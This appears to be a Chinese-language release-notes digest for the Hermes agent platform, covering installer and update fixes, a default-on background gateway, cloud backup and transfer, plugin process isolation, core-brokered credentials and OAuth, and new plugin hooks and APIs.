扫描显式传 `--untracked-files=normal`，不受用户 `status.showUntrackedFiles=no` 影响（`:155`）；fork 仓库或目标树读不到时退回全部暂存。交互终端在暂存之前先问"更新后保留这些改动吗"，答否就删掉本来会被暂存的内容、不留 stash 条目；目标就是 HEAD 或其祖先时不问——此前 HEAD 已在 origin/main 上也会问，答"n"会在一次空更新里删掉改动（`hermes_cli/update_cmd.py:1415-1417`）。安装器自己也学会了等待（commit id: 05348a）：对 Desktop 安装重跑 install.sh 曾在构建一步撞上"an update is still running"直接失败——Desktop 的宿主网关活得比应用久，它的启动步会运行脱离的默认插件安装器，install.sh 搬移检出、同步依赖期间那个子进程重启到了新树上；

现在重跑的安装等待运行中的更新完成。

**"在后台保持 Hermes 运行"此后默认开启**（commit id: 34141e9f1e、a18a520dad、90da26eeb8、8bd2f07902、ad81e5da21、81fd13708e、1905204169）。消息、移动端与定时例程都需要网关常驻，但安装向导的服务问题此前默认拒绝，多数安装跑成了无后台进程——功能看起来"时好时坏"，根子在这里。安装向导的服务问题默认改为 Yes，并在未接消息平台之前就询问；已记录的拒绝与已安装的服务仍被尊重。配套一串命令面：`hermes gateway service-status --json` 输出一行只读的 JSON（可用性、后端、安装态、选择、托管、原因，`hermes_cli/gateway_runtime_cli.py:93`）；`gateway install --decline` 记录退出选择；`install --if-missing` 在容器、托管安装、Termux、无服务管理器主机上降级为成功退出；Windows 非管理员账号落到每用户启动文件夹，无控制台运行不弹 UAC；install.sh 与 install.ps1 各加 `--install-gateway-service` 与 `--no-gateway-service`。启动与关闭的往返保证不误停、不误重启网关，launchctl enable 的范围缩小，服务状态子进程钉住 UTF-8 编码。默认常驻改变了无网关用户的进程形态，纯仪表盘用户由 sessions-only 模式接住。

Windows 上网关换启动方式（计划任务迁到别的定义、或迁到 Startup 文件夹）之前先盘点别的启动器（commit id: 33bf75438ea、8a306e24b39、24cc794f1cc、3db29cfe5d5、4d559ec3c8b、ebb344afb2d、770408eb700、bfbda27767a、887ad2be706、6ea8a6dfbda）：计划任务与 Startup 登录项都能启动同一个网关 home，迁移只处理自己认的那一个，残留的启动器就是双重启动。现在的迁移把"还有谁在启动这个 home"查清才动手——只接本安装的任务，全用户 Startup 文件夹里的后端拒绝移动，任务与 Startup 项同时指向同一后端时拒绝，别人的登录项可能运行这个 home 时也拒绝；任务的启用状态读不出来按拒绝处理，UTF-16 编码的 Startup 脚本能读了、可能启动它的脚本读不出来时同样不动；提权或 session-0 会话里的运行拒绝执行 `--restore` 与未完成迁移的回滚；被记录为停用的任务只在回滚运行时临时启用、结束后恢复停用。

包管理器（pm，Hermes 自己的 Python 包管理线）修了三处判断（commit id: fe95d0、c314285f07、2d1d1c9630）。`pm install --without` 此前去不掉一个已记录的 extra（可选依赖组），现在可以去掉并保持去掉。构建的条件标记（requirement marker，比如 `python_version < "3.12"` 这类真假判断）此前用调用方进程的环境判断，而构建自己的评估问的是目标解释器——包管理器可能跑在一个引导用的 Python 下，两边环境不同就各说各话；构建现在把自己的解释器传下去，构建时省掉的与加载时跳过的完全一致。固化的 Python（python-build-standalone 发行版）在 sysconfig 里记录 clang 系的编译命令，Debian/Ubuntu/WSL 这类只有 gcc/g++ 的主机上每个带 C/C++ 的源码包都装不上；clang 缺失时改用 gcc/g++ 构建并补齐链接器与归档器设置。

安装的速度也整了形（commit id: 21ad7f733f8、d1161756990、319345ea200）：互相独立的缺失工具按依赖波次并发安装，工具准备、暂存与摘要刷新并行推进；单条下载连接 20 秒封顶，死掉的主机几秒内就换镜像，不等 TCP 超时。

pm 环境的出身随后有了可证明的标记（commit id: a2350b、11fb153bce）：PM 创建的每个 venv 在 pyvenv.cfg 写 `hermes-pm-built = true`，外部 Python 建的 checkout venv 不再被误认成 PM 时代的安装、把没记录选择的数据根的 extras（`all` 连同它包含的一切）带进每一次同步；整选同步的 pre-PM 携带归 `sync_venv` 一处所有（`pm/extras.py:504` 的 `first_generation_selection`）。

**doctor 的 PATH 检查按 shell 的读法重写了**（commit id: 68eade 起约 25处，词法分析在 `hermes_cli/doctor_platform.py:726` 的 `_shell_words`）。此前的检查用逐行正则找 PATH 行，shell 真实的语法让它误报成一线：`PATH=x cmd` 只为一条命令临时设 PATH，被当成永久修改；`PATH+=` 追加、`>&` 与 `&>` 重定向、`$(...)` 与反引号、双引号里不转义的反斜杠、"只有成词才开注释"的 #、与 PATH 无关的 `PYTHONPATH=`，各有一类误判。判定基准也从"配置文件写了什么"换成"进程实际继承了什么"（commit id: 68eade、4134fe929a）：启动器自己垫上的前缀计入（commit id: 02b71a），.env 的 PATH 行替换之前的继承值保留（commit id: 48bcfb，`pm.install.activate` 同步修复，（commit id: 793483））。`~/.local/bin` 按完整的 PATH 条目在任何 home 拼写下匹配，`~/.local/bin/<dir>` 与 `~/.local/bin-tools` 这类前缀同名目录不算（commit id: 0b4960、0300313a3f、cfe71d3226）；读不了的 bash 登录文件跳过而不是误读，bash 实际读哪个登录文件就认哪个（commit id: 66e141、e728e6f9ce）；fish 的配置按 XDG_CONFIG_HOME 读（commit id: d42dd0）；shell 留着不展开的 home 条目不计入（commit id: 5ecab7）；解析不了的 PATH 条目不再让检查停下（commit id: 55335a）。启动器可以声明自己进程的安装状态目录（commit id: 4f676a）；创建链接时同名的命令出现了就先检查再链接、绝不覆盖（commit id: 38e7da）；密封包的 CLI 链接被接受、`~/.local/bin` 不在 PATH 时给出警告（commit id: 51b93b）。doctor 的检查从此说的是 shell 将来真正会做的事。

**兼容与迁移。** 对外部插件的向后兼容走一张显式兼容清单（`COMPAT_MANIFEST.json`），仓库自己的代码和测试禁止使用兼容路径，CI 有专项检查。从 OpenClaw 迁移是一等公民：`hermes claw migrate` 自动导入它的人设文件、记忆、技能、审批名单和密钥，支持先预览再执行。存储重构把 `agent/message_content.py` 与 `agent/context_compressor_retry.py` 折叠进 `session_rules`/`turns.py` 后，按旧名 import 的目录插件加载失败——兼容层携带目录插件确实引用的回合辅助函数直到 v0.27.0（commit id: b1db37、1f0103a89f），Honcho 记忆插件恢复注册（commit id: 6cc221）。桌面端的分发随后解决了一个 AppImage 特有的结构问题（commit id: 0a8e23 起 10 余笔）：AppImage 每次启动把自己挂载到一个新的 `/tmp/.mount_*`，捆绑载荷、`~/.local/bin` 的 CLI 链接与 Desktop 启动的网关全都运行在那个挂载上——应用一退出挂载就消失，CLI 链接悬空，网关因为解释器与扩展模块 mmap 自消失的挂载而在 30 秒内总线错误死掉；

现在载荷从一份稳定的每构建副本运行，AppImage 的挂载路径被挡在网关环境之外、打开的 Desktop 与安装过的网关单元各自保留自己那份载荷副本、CLI 链接随新副本前进，打包检查比较符号链接目标、载荷缺失或与准备的不一致时打包失败。终端仿真侧一处：PTY 里裸 LF 按本义处理（commit id: 84ee86）——PTY 已在程序表示换行处发出 CR LF，孤立的 LF 应当下移一行、保留列；`convertEol` 强行把每个 LF 转成 CR LF，全屏 TUI 的光标寻址重绘（定位到缩进列、清除、发裸 LF 开始下一缩进行）从第 1 列重新开始，滚动重绘后画面错位。

**密封包迁移对旧检出的处置各有各的界限。** 从旧检出迁移到密封分发包（bundle，桌面与网关的密封载荷）之后，桌面端要修复残留在 PATH 与 profile 别名里的旧启动器。修复动作各自有界（commit id: c161f16c92a、631ac8d5a8f、972435b8129、1c6f9cf0c81、e30df115ee5、cc610710669）：只修缺失的受管检出对应的启动器，替换过期的 POSIX 启动器是原子的、且只在确认拥有时动手，被接受的迁移留下的过期源启动器可重试修复；profile 别名用到的 CLI shim 被误删时恢复，切换安装源时把生成的 profile 包装器从源检出上重指到新副本；动手修包装器之前先验证要写入的启动命令本身能跑。检查旧检出全程离线（commit id: 8b144c0dfe5、327a32b06b0、bb55baafcf0、37a15026b6c）：用包管理器自带的 git、共享子进程环境、不联网探测，报告的版本读源检出自己的 release tag 而非占位值。

**备份与迁移到云有了一条完整通道**（commit id: 80e776、0695cbbbab 起 20 余笔）。桌面端 Settings 新增 Backup & Transfer 区：对当前档案执行 `hermes backup` 并保存归档；"Transfer to Hermes Cloud" 走 Nous 登录、选团队与云 agent、确认替换面板，然后备份、8 MiB 分块读取、multipart 上传、轮询云端的恢复。接收侧是 `hermes import <zip> --keep-host`：替换一个云 agent、保留宿主自备的设置——auth.json 目的端保留自己的 Nous Portal 登录（归档里的 Nous token 永不写到磁盘）、config.yaml 的宿主配置键（模型、提供方、fallback、dashboard、cron 等）保留目的端值、`.env` 的 NOUS_/HERMES_/TOOL_GATEWAY_/API_SERVER_KEY 行原位保留、skills/ 与 memories/ 完全按归档替换；

导入先写一份完整备份作撤销点，`hermes import <它> --force --keep-host` 能把 agent 还原回去。s6 容器里网关持有 state.db，普通导入拒绝；`--keep-host` 把网关槽位标为单次运行、经控制 socket 请它排空退出、等档案锁、恢复、再启动槽位。实现随后收拢成单一恢复流程（commit id: 08e252）：keep-host 是 `_import_members_exclusive` 内的每成员策略、在同一份独占维护预约下走导入自己的路径校验，撤销是忠实的替换——此前包在 import 外面的第二套恢复写出过越界的 auth.json、经符号链接清空过 skills。传输与撤销的边界也各有修复：失败保 Undo（永远恢复该 agent 的第一个撤销点）、恢复请求发出前才可取消、缺 `import_keep_host` 能力的云 agent 在读取前就提示需要更新、迁移到达的 messaging bot 到达即关、迟到的重试块不截断新字节、撤销带走被覆盖的外部记忆文件与随传输而来的 profile。

本地 headless 安装也有了整体迁去 Hermes Cloud 的命令：`hermes cloud transfer` 把一个本地 headless Hermes（profile、会话、配置、凭据）打包迁移成云 agent，实现为带撤销归档的传输流程（`hermes_cli/cloud_agents/transfer.py:73` 的 `TransferResult`，失败持 undo archive）：创建云 agent、上传、等待就绪（`:151` 的 `wait_ready`）、可达性检查（`:215`）；调度任务迁到云端时一律以暂停态到达，兼容旧版本云端的接手（commit id: 3ef615ff95、366f6bab0f）。

**第三方插件的进程隔离（可选）。** `plugins.isolation: host` 开关打开后，所有非内置插件导入到一个按 profile 按需启动的独立宿主进程里，宿主只带该 profile 的环境变量；插件拿到的上下文是 Hermes 注册的远程代理——tools、hooks、commands、skills、provider 对象都隔着进程边界代理过去，处理器可以反过来调用 ctx 回到 Hermes（可重入：Hermes 等它的答复，同时照常服务别人）。每条用户代码的导入路径要么路由进宿主（通用路径、记忆/上下文引擎/cron、模型提供方 profile 经不含凭据的提取缓存、dashboard API 经 ASGI 桥），要么明确拒绝；宿主与托管提供方之间的方向随后也打通了（commit id: 699a662228）：`plugins.isolation: host` 下，插件 API 收到可调用对象参数（比如记忆提供方契约里的 `notice_callback`）时，此前传过去的是 Opaque 占位符——守契约的提供方拿到 TypeError，报错还指向余额问题，排查方向完全错。现在宿主侧的可调用对象以引用跨进程（`gateway/../plugins` 宿主的 `obj_invoke`，`plugin_host.py:455`、`:460-470`）：调用参数里的回调注册一个弱引用（绑定回调随它的接收者——网关每回合新建的 agent——一起死，所以什么都不被钉住、陈旧引用在子侧解析成已释放的空操作），子进程把它还原成代理、经 `host_invoke` 回调，参数按回调声明的参数类型重建——提供方发出的 AgentNotice 以真实的数据类到达宿主。插件会话侧的注册对应接上（`plugin_session.py:82`）。

一张表列出哪些东西不能跨进程（活跃的网关对象），`hermes plugins validate/show` 的静态审计就按这张表检查。宿主进程崩溃会带着插件重启（次数有上限）。默认仍是进程内（in_process）：不开就什么都不变。动机写在提交说明里：共享池部署中，绝不能在一个装着另一个租户数据的 Python 解释器里跑某个租户的插件代码——而且不打算让插件开发者感知租户的存在，隔离是宿主侧解决的问题。更新流程也补了一个时序洞（commit id: 807b3f、65fe9d045ae、8e3272bb7dd）：`hermes update` 此前用上一个发布写的 systemd/launchd 定义重启网关——新网关要等 boot 才重写 unit 文件，重写还落在依赖重建期间；

现在依赖就绪后、网关重启前，按内容差异重写全部 profile 的启动文件（systemd 用户/系统级加 daemon-reload、未加载的 launchd plist、Windows 启动脚本，`hermes_cli/update_launch_files.py:23` 的入口、`:66` 的分发表）；checkout 搬移后仍未加载的模块（回执结算、集群重启、Windows 环境构建、取证）统一在提交点预先装载（`hermes_cli/update_cmd_commit.py`）。用旧定义重启新代码的窗口从此不存在。

**插件碰不到订阅凭据，请求由核心代发。** 需要用用户 ChatGPT/Codex 订阅的插件（比如实时语音要生成 OpenAI Realtime 的客户端密钥），不再各自带一份 `~/.codex/auth.json` 的读取加刷新逻辑。那样做的风险很具体：Codex 的刷新令牌（refresh token）是**一次性的**，两个刷新器同时跑，插件那个会跟 Hermes 上锁的刷新流程赛跑，最坏把用户整个令牌族（token family，一次登录派生出的全部令牌）作废。凭据的经手路径改成这样：

```mermaid
sequenceDiagram
    participant P as 插件
    participant C as Hermes 核心
    participant O as chatgpt.com / api.openai.com
    P->>C: credentialed_provider_request()（已在 plugin.yaml 声明 requires_auth: [openai-codex]）
    Note over C: 声明在安装时展示、hermes plugins show 可见；<br/>目录重新固定版本时新增声明要用户同意
    C->>C: 凭据由核心的锁定刷新流程解析（按 profile 隔离）
    C->>O: 附授权头发出（只发这两个主机，绝不跟随重定向）
    O-->>C: 响应
    C-->>P: 只回状态码、响应头、响应体（凭据不经插件的手）
```

凭据的经手面从"每个插件各拿一份"变成"只有核心"，这不是加一层加密的事，是改谁经手凭据。

**插件自带的 OAuth 客户端同样归 Hermes 托管。** 上面解决的是"用平台订阅凭据"的插件，这一条解决"用用户自己的第三方 OAuth 客户端"（Google、Microsoft、Notion 等）的插件：插件不再自己跑授权流程、自己保管刷新令牌，而是在 plugin.yaml 里用 `oauth:` 段声明客户端。登录、刷新、注销全部收进 Hermes：`hermes auth add|status|refresh|logout <plugin>:<id>` 走 PKCE 登录（一种授权码流程的防劫持变体），授权结果存在活跃 profile 的 auth.json 里（`plugin_oauth` 段，按插件 key 分键隔离）。配套三条纪律：`credentialed_provider_request` 只给声明过的 https 443 端口主机附带 bearer，刷新在 auth-store 锁下进行，插件自己的条目先于核心 provider 解析，防止同名的核心提供方抢占；每份授权存一个指纹（token URL、主机、scope、客户端变量），插件版本动了其中任何一项就回到未登录状态，要用户重新走一次同意——改动藏不过指纹；client secret 每次 token 请求前才读取，不在内存里常驻（commit id: b1b4ef）。目录重新固定版本时，把授权页换到另一个主机也要先进同意差异清单（commit id: c3d3b1）。两条合起来，插件的凭据边界是完整的一条线：平台订阅凭据和第三方 OAuth 凭据，都由核心代管，插件只声明"我需要什么"。

**连接器的文件传输线。** 连接器（connector，经网关接入外部服务的工具，比如查邮件、读网盘）的文件也能作为工具的输入和输出。上传侧：工具入参要带文件时，客户端先向网关 POST `files/upload` 换一个预签名存储 URL（presigned URL，服务端临时签发的直传地址），文件直接传进存储；下载侧：工具结果里带预签名下载 URL。客户端的 `stage_file`/`put_file`/`get_file` 只用网关返回的那份头去访问存储，网关的 bearer 令牌（登录凭据）始终不会发给存储服务——经手凭据的面继续收在网关手里。连接器返回的文件统一存到 `<home>/downloads/connectors`，这个目录按媒体缓存同样的规则记为可信，于是下载下来的文件在 strict 媒体模式下也能继续转发（作为 MEDIA: 附件，或作为下一次连接器调用的文件输入）。

**每个 agent 可以各有关闭的连接应用。** 同一 Nous 账号下登录的 profile 共享连接的应用，桌面端的 "Available to agents" 开关此前写的是账号级的 Portal 成员策略——为一个 agent 关掉 Gmail，所有 agent 一起关。现在每个 profile 保留自己的 `tools.connectors.disabled_connectors` 清单（commit id: e7ac2e11bd1）：关闭的应用从搜索命中与 schema 里剔除、在该 agent 的应用列表里标为关闭、调用在发出之前被拒——Portal 与网关都不用改。桌面端的开关写 profile 清单，只在重新打开应用时写一次成员策略、以解除旧的账号级关闭；CLI 对应 `hermes [-p agent] connectors enable|disable <app>`。文档写明边界：这是用户自己 agent 之间的偏好设置，能跑代码的 agent 仍能拿用户令牌直调网关。边角四处（commit id: dd7949316e9、c303dd20551、4b26e0f5398、3ea074aa30b）：进程竞争时每个 agent 的开关都保留；文件暂存之前先拒绝关闭的应用；一次连接多个应用只拒绝对该 agent 关闭的那些；重新拼写的应用名绕不过开关。

连接器的调用语义：execute 是**每次请求单个调用**——失败状态码的响应体若带着调用错误（错误码 + 错误族），就作为该调用的错误条目交给模型，模型看到的是"TOOL_NOT_ALLOWED"而不是一句"连接器网关请求失败"，能据此自己想办法；重试规则收紧到 502/503/504 重试一次、429 仅当 Retry-After 写明等待不超过 10 秒时重试一次，且沿用同一幂等键（让网关能认出重复提交，不重复执行）；对端还是旧网关时自动回退批量形式并记住它的形态。`CONNECTION_EXPIRED` 与 `CONNECTION_REQUIRED` 一样保留卡片和链接行为，措辞换成重连。每条失败的日志级别是 WARNING，回合与工具调用 ID 逐层传到网关（经同意的操作能说清是哪次调用发起的），文件输入被拒按错误类计数进指标。

**插件钩子新增三个新能力。** 其一，`register_hook(..., hold_stream=True)`（commit id: 2eec2a、83b4128032）：要改写回复的插件（脱敏、策略过滤这类"必须在用户看到之前过目"的场景）可以声明扣住流式输出，等 `transform_llm_output` 处理完再放行。声明挂在钩子的注册句柄上，注册在声明就在、注销就失效，且只对加载它的那个 profile 的插件管理器生效；普通的 transform 注册保持流式（声明是可选项），把旗子挂到别的钩子上会被忽略并给一条警告。其二，`ctx.side_question`（commit id: a8db83）：插件可以在一个回合结束后，向会话自己的 agent 追加提问拿答案——插件不用自己养一个模型调用链，问的就是正在服务这个会话的那个 agent。其三，`pre_llm_call` 可以否决一个回合（commit id: ad9229、792330dc91、c0bcfe2bb2、4061818385，issue 57364）：数据防泄漏、隐私、合规这类插件需要在"这句话发给模型之前"把它拦下，此前这个钩子只能往用户消息里追加上下文。任何回调返回 `{"action": "block", "message": ...}` 就算否决，多个回调都否决时第一个有效的生效、没带 message 的被忽略（`agent/turn_context.py:1233-1238`）；

被否决的回合不进生成循环，block 消息直接成为本回合的助手回复，转录里仍是一对正常的 user→assistant，`turn_exit_reason` 记 `blocked_by_plugin_pre_llm_call`、模型请求次数为零（`agent/conversation_loop.py:1616-1618`）。"被拦的话不离开本机"要按"谁会读这一行"逐个检查：不起会话标题（起标题本身也是一次模型调用）、不做外部记忆的预取与同步、不触发后台复盘、不做回合开始时的压缩——钩子为此挪到压缩之前，因为压缩摘要会引用最近的用户消息——也不做回合结束后的 micro 压缩（`agent/turn_finalizer.py:732-733`）。存储方式返工过一次：第一版只把占位文本写进 `api_content`，而这个字段只有主循环重放时才读，压缩、`session_search`、外部记忆提供者、复盘摘要读的都是 `content`，被拦的原话会在下一次压缩或搜索时到达模型；

现在这一行的 `content` 就是占位文本 `[Message withheld: a pre_llm_call policy hook blocked it.]`，原话只存进 `display_metadata.withheld_prompt` 供界面显示，交给记忆提供者的整行数据先去掉这个键（`agent/turn_context.py:834-836`、`agent/message_metadata.py:81`）；`/retry` 与 `/undo` 先把占位换回原话再动作。失败时放行：回调抛异常或超过 `plugins.hook_callback_timeout`（默认 30 秒）只记日志然后跳过、回合照常——与 `pre_tool_call` 的超时即拦截正好相反（`agent/shell_hooks.py:44` 的 `_BLOCKING_EVENTS` 只含 pre_tool_call），文档要求策略类钩子自己捕获错误、判断不了就返回 block。

**on_session_open：插件看见会话打开的那一刻**（commit id: e412d4 起的一组）。插件此前没有办法在会话打开时行动：`on_session_start` 要等第一个 agent 回合、重新打开的会话永远不触发——记忆提供方没法预载上下文，状态展示方没法把会话标成打开（#89385）。新钩子在网关的规范权威上触发：客户端连接附加到一个它尚未附加的本地会话时（`gateway/session_open.py:88` 的 `invoke_hook`，session.create 的开放最终也走到这里），参数带 `session_id`、`platform`（cli/tui/desktop/acp 这类）与 `reason`（create 或 resume）。克制的细节都在：同一个打开只触发一次——客户端已持有的附件快照轮询与重连的事件重放什么都不发，没有进程级全局去重集；

钩子在属主 profile 的运行时作用域下跑，多路复用网关只派发给那个 profile 的插件管理器（`gateway/session_authority.py:1285` 附近的执行戳注释）；经 `hermes_cli/plugins.py:1052` 的 `hook_unused_nowait` 判定，没有订阅方就不起线程；经典 CLI 进程里不跑插件代码（PLG-7 纪律）。交付的时序有讲究：打开回执从不等钩子，会话下一个被认领的回合等它——插件在模型之前看到打开（`gateway/session_controls.py:701-702` 的 `open_local` 调用点）。随后五处把这个约定各自立稳（commit id: 180581、ce8359ef2a、32e147dcb1、d9028f3088、e0722ac821）：钩子在 attach 之前排队、跳过重连；

回合对钩子的等待有界、失败不留 stuck executing 戳；超时在循环外读；挂起的交付不扣住后来的打开、没订阅方不起线程；已完成的交付不被下一个扣住。

**插件 API 又铺了四块**（commit id: 450ece、aa39347712、660eb55fc8、f39868fd6a）。`ctx.register_session_env(scope, names, resolver)` 让插件给每个会话的命令注入自己的环境变量值（`hermes_cli/plugins_session_env.py:34-48`——`HERMES_*` 前缀保留给核心，名字有合法性与大小写检查）；插件有了自己的 JSON-RPC 方法与会话作用域的插件事件（commit id: aa3934，`gateway/session_plugin_rpc.py:16-24` 的离循环执行——慢插件或挂起的插件不占核心共用的默认线程池）；

工具与钩子拿到压缩稳定的 `conversation_id`（commit id: 660eb5）——插件跨压缩追踪一个会话有了稳定的键；`llm.oneshot` 的辅助任务接受 schema 参数，回复按 JSON Schema 校验并走既有的脱敏（commit id: f39868，`agent/oneshot.py:144-149` 的校验——核心依赖缺 `jsonschema` 库时在任何模型调用之前直接报错）。脱敏函数随后进了公共 API（commit id: 791096）：`agent.redact.redact_sensitive_text`（`agent/redact.py:1441`）列入 `plugin_api.json` 白名单（`hermes_cli/data/plugin_api.json:133`）——插件给 `ctx.llm` 发文本之前可以在任意点脱敏，比逐个调用点加参数通用。同一窗内还回退了一次过度设计（commit id: 9fc5a3、f4c1473f22b）：`llm.oneshot` 曾扩展出 schema/redact/parsed 三参数的发布形态，实际无人使用（桌面、内置插件、TUI 都不用），已撤回并给出替代路径——插件前端走自己的 RPC 方法加 `ctx.llm.complete_structured`；

未知任务名的拒绝也随之撤销，恢复 `auxiliary.<task>` 配置行为，结构化解析保留"先取 fenced 块、取不到再解析整条回复"且后一种解析失败不吞掉已得到的答案。vault 与浏览器的后端面也向插件开了一格（提交见 `hermes_cli/data/plugin_api.json:34-35`）：`agent.browser_page_backend.BrowserPageBackend` 与 `agent.vault_backends.base.LoginBackend` 进插件 API 白名单（`:16` 的 `VaultItemMeta` 同批）——插件可以挂自己的浏览器页面后端与登录凭据源。

**插件治理的入口也在收紧**（commit id: ca1748、0502fe0597、5819226468）。kill list（插件停用清单）此后对插件包与 dashboard/TUI 的启用开关同样生效——通道再多，一票否决只有一处；插件可以 import 什么有了一份对外发布的清单（commit id: 0502fe，校验器按清单对私有导入给出警告、暂不拒绝）；无人值守的插件更新有了一个统一开关与一个手动动作（commit id: 581922）——更新节奏从各插件自便变成网关统一管。渠道插件化的第一个案例也随之出现（commit id: e1f7b5、0acc079a01f）：腾讯元宝（Yuanbao）渠道整体移出核心、迁入社区的 Labs 插件，平台名、工具名、环境变量与配置键全部不变；

插件的自动更新转为默认开（commit id: 3250cf5eae1）：`plugins.auto_apply` 对从未选择过的安装默认生效，网关的每日插件检查经与 `hermes plugins update` 相同的扫描/同意管道应用目录重钉与跟踪的 Git 拉取；`hermes plugins auto-update off`、桌面开关或显式 `plugins.auto_apply: false` 都能退出，显式写的值被保留。无人值守更新配套通知：每次检查后，下一个有人看到的回合收到一条通知，逐插件写明更新（旧→新 commit）与退出命令；需要评审或失败的插件各一条通知并附要执行的命令——待评审不每天重复，出现更新的目标再次报告。包管理器另有下载通道的开关（commit id: c6f26285fdc）：`security.require_https_downloads` 让依赖下载退出纯 HTTP 的 npm 镜像。

曾启用过它的安装由 `hermes_cli/left_core_migration.py` 按判据自动安装目录插件，插件缺席期间 `yb_*` 工具保持关闭、密钥不下发子进程。仓库本身也在为打包做准备（commit id: 296308、4c703764759）：state 模块迁入 `hermes_agent/` 包，仓库根留旧名兼容壳——`hermes_agent/compat/finder.py:10-16` 的元路径 finder 按 moves 表最长前缀把旧 import 名映射到现名并返回同一个真实模块对象（旧名新名共享状态、改名可链式，`hermes_agent/compat/moves.py:7` 当前为空表），仓内代码用别名会被 lint 拒绝。两条迁出线随后收尾。Telegram 的进程外发送器整体住进插件（commit id: 471537）：`tools/send_message_senders.py` 的 `_send_telegram` 及其重试、文本、媒体、相册与格式化辅助搬到 `plugins/platforms/telegram/standalone.py:1-8`（模块注释写明这是按网关适配器同样方式搭的一次性 Bot API 客户端，覆盖 `hermes send`、`send_message` 工具与独立 cron 投递），注册为 PlatformEntry 的 `standalone_sender_fn`（与 Signal 同一形态）——核心不再导入 Telegram 插件，插件也不再导入核心的私有发送器，字幕拆分与结果脱敏的小份本地拷贝让插件只靠发布的 API 活着。Honcho 记忆的专用代码也离开了核心（commit id: 693315、1d70b4a489）——记忆提供方的收尾迁移，与 Yuanbao 同一个方向：核心只留接口。

**插件的手册随后厚了两页**（commit id: 3845db、32f9c1f6b3）。`ctx.register_idle_task(name, fn, *, interval_hours, min_idle_hours=2, first_run="defer")`（`hermes_cli/plugins_idle_tasks.py:1` 的模块注释）把无会话的后台工作挂上技能策展人的调度器：所有驱动策展人的地点（网关各档案的 housekeeping、CLI/TUI 启动维护、serve 的维护 tick）经同一个 `run_idle_jobs()` 轮询，走策展人既有的门槛——最小空闲检查、间隔的首观察顺延一次（`first_run="immediate"` 退出）、O_EXCL 认领文件保证任务不与自己在任何线程或进程上重叠；

状态按（档案、插件、任务）存 JSON（last_run_at、run_count、last_status 等），异常记档、绝不抛进 housekeeping；注册本身是 PluginRegistration，卸载即停。`ctx.fork_session(token, prompt, *, tools=(), max_iterations=8, ...)` 把 Hermes 自己的后台审查（回合后分叉活 agent、窄工具清单跑有界多步、下个活回合取消）开放给插件，由新的仅同意能力 `llm.session_fork` 门控：租约复用 post_llm_call 的 side_question_token（同一 TTL、回合已移动即拒、无令牌不给无人值守回合、每回合一次兑换），同模型分叉逐字节重放捕获的系统提示词与 tools[]，工具白名单必须是会话 tools[] 里已有的名字，审批自动拒绝，分叉的输入量只能下调、迭代至多 16，用量记回父会话（`plugin_fork:<id>`）。post_llm_call 随后带上只读的 review_signals（commit id: 674412；

`agent/review_signals.py:53` 的 `build_review_signals`、`:22` 的拒绝修改映射，经 pickle 与跨进程仍是普通 dict）：技能与记忆的提醒计数、两个间隔、本轮哪些触发器点火、到期的触发器是否真的分叉了后台审查——插件做回合后工作可以跟着用户调好的节奏走，不必自己数工具调用。`ctx.redact_text` 补上 URL 凭据清洗（commit id: e8fc0d）：`/resume?token=<secret>` 这类链接里的不透明查询凭据此前被留下，而插件清洗的文本正是要离开这台机器的那类。两个新 API 标记为 experimental（commit id: aaf648）：fork_session 被拒时返回 None、host 隔离下抛 `PluginHostUnsupported`；

空闲任务的契约是自限时长、小批检查点、可安全重复。

**技能安装的并发随后理顺**（commit id: 315719、e116f9a408、556914dd3e）。1 秒的安装锁等待让同档案的并发安装直接失败（档案创建一次 spawn 每个技能一个安装），现在整队最多等 10 分钟，锁的等待与文档改为描述整个排队；hub 扫描端点此前拿着进程级 `_SKILLS_PROFILE_LOCK` 跨网络抓取，改为只用档案级范围；失败与中断的 quarantine 写清理自己的 mkdtemp 暂存目录，不再留一棵读作"待审"的半截树。gemini-live-bridge 插件随后改名 livetalk，版本固定在 v2.0.0（commit id: 4436eb）。插件 API 又铺了三块（2026-11-25）。插件可以读取会话是怎么创建的、有哪些被委托的子会话与分叉（commit id: f261cd，`hermes_cli/plugin_session.py:33` 新增的读取面）——分离分叉的来源按分叉身份报告（commit id: 6601d7），运行与清理共享同一份分离分叉身份（commit id: 2506f5）。网关的沉默判定函数发布给平台插件（commit id: c8bb96）：`gateway.response_filters` 的三个函数进插件 API 白名单——整条回复是不是沉默标记、剥掉收尾的沉默标记、无人等待的运行（cron、webhook）更宽的沉默判定；文档写明这些是文本检查，tool 与 oneshot 是启动标签（commit id: 216119）。插件还能知道网关会话正等在哪个提示词上（commit id: 06296e，`gateway/session_prompt_hooks.py` 新增的会话提示钩子）：待决提示表的拷贝是惰性快照（commit id: 2578b5），owner 作用域内的提示参数脱敏（commit id: bbdcb7）。`store.lineage` 的读取只返回自己的 ID、离链回退写进指南（commit id: 1dd65c、92f61fa16d、bbdc728912 的文档）。共享指标（shared-metrics，安装快照的每日统计）补了三笔：快照数出群聊（commit id: 29cfe1）、写明安装由谁托管（commit id: 5bfa6f）、房间存储读不了时保留每日快照（commit id: 00522b）。

**插件 API 宿主侧线程插件上线**（commit id: ad3c2b）。插件此前只能整份常驻；现在插件可以在已发布的插件 API 上托管自己的侧线程（side-thread）——插件经 API 起一个自己的会话线程做后台工作，生命周期由插件驱动。配套把 fork 的授权面收紧：`fork_tools` 只授予已交付给 fork 的工具，命令租约在自己的回合回复之后继续存活（commit id: a735ea）；fork 的授权绑定到活的插件加载与它的 profile，插件重载后旧授权不再有效。插件 slash 命令可以显式选择在回合中途运行（commit id: f47689）——此前命令只在回合边界派发，中途调用一律排队；busy 插件命令按空闲派发同一套规则解析名字（commit id: de7d4c），每个 busy 命令持有自己的 Ctrl+C 等待，回合与中途命令的 clarify 提问共用一个面板所有者、不再互相顶替。`on_tool` 钩子收到的是重建并脱敏过的调用参数副本（commit id: 41ef60）——钩子改参数不再直接写进工具的真实入参。分离分叉（detached fork）的审批在任何人工界面弹出之前先拒绝（commit id: 17ce5）——没人看着的会话不弹审批卡，fork 检查归入 `_human_decision` 的职责、追问挪进 `_ask_human`（commit id: aad776）。

